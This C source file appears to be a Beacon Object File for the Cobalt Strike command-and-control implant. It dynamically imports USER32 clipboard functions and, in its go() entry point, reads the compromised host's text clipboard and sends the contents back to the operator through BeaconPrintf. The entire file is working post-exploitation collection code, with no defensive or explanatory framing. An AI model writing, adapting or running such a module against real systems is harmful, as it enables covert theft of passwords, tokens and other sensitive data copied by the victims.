#include <windows.h>
#include <string.h>
#include <winuser.h>
#include "beacon.h"

DECLSPEC_IMPORT WINUSERAPI BOOL WINAPI USER32$OpenClipboard(HWND);
DECLSPEC_IMPORT WINUSERAPI HANDLE WINAPI USER32$GetClipboardData(UINT);
DECLSPEC_IMPORT WINUSERAPI BOOL WINAPI USER32$CloseClipboard(void);
DECLSPEC_IMPORT WINUSERAPI BOOL WINAPI USER32$IsClipboardFormatAvailable(UINT);

void go() {
    HANDLE hClipData = NULL;
    char* pClipText = NULL;
    
    if (!USER32$IsClipboardFormatAvailable(CF_TEXT)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] No text data available in clipboard\n");
        return;
    }
    
    if (!USER32$OpenClipboard(NULL)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to open clipboard\n");
        return;
    }
    
    hClipData = USER32$GetClipboardData(CF_TEXT);
    if (hClipData == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "[!] Failed to retrieve clipboard data\n");
        USER32$CloseClipboard();
        return;
    }
    
    pClipText = (char*)hClipData;
    if (pClipText == NULL || strlen(pClipText) == 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] Clipboard is empty\n");
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] Clipboard contents:\n%s\n", pClipText);
    }
    
    USER32$CloseClipboard();
}
